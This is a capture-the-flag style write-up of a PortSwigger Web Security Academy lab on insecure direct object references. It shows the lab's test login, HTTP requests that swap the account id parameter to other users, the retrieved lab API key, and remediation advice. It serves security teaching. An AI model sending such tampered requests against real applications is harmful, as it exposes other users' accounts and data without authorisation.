# Lab 05: User ID Controlled by Request Parameter

- **Platform:** PortSwigger Web Security Academy
- **Category:** Access Control
- **Difficulty:** Apprentice
- **Status:** Solved

## Objective

Exploit horizontal privilege escalation to access another user's account information and retrieve the API key of `carlos`.

## Exploitation

1. Log in using the provided credentials:
   - **Username:** `wiener`
   - **Password:** `peter`

2. Navigate to your account page.

3. Observe that the URL contains your username in the `id` parameter.

4. Send the request to **Burp Suite Repeater**.

5. Change the `id` parameter from `wiener` to `carlos`.

### Modified Request

```http
GET /my-account?id=carlos HTTP/2
```

6. Send the modified request.

7. Observe the response and retrieve the API key belonging to `carlos`.

### Retrieved Information

```text
Username: carlos
API Key: hpPo5mnlQ6kkkLtmlbL0F8DHjs7A4JGx
```

8. Submit the retrieved API key as the lab solution.

## Alternative Payloads

The following are alternative ways to manipulate the user ID, depending on how the application handles requests.

**1. URL parameter**

```http
GET /my-account?id=carlos HTTP/2
```

**2. URL-encoded parameter**

```http
GET /my-account?id=%63arlos HTTP/2
```

**3. Query parameter with a different username**

```http
GET /my-account?id=administrator HTTP/2
```

These are testing variations, not confirmed working payloads for this lab. The successful payload was `id=carlos`.

## Result

Successfully accessed `carlos`'s account information by modifying the `id` parameter and retrieved his API key. Lab solved.

## Key Finding

The application trusted the user-controlled `id` parameter without verifying whether the logged-in user was authorized to access the requested account.

## Important Technical Explanation

- **Horizontal Privilege Escalation:** Accessing another user's data at the same privilege level.
- **IDOR:** Insecure Direct Object Reference allows unauthorized access by manipulating object identifiers.
- Changing `id=wiener` to `id=carlos` exposed another user's account information.

## Remediation

- Verify resource ownership on the server side.
- Enforce authorization checks on every account request.
- Never trust user-controlled parameters for access decisions.
- Use indirect references where appropriate.

## Reference

[PortSwigger – User ID Controlled by Request Parameter](https://portswigger.net/web-security/access-control/lab-user-id-controlled-by-request-parameter)
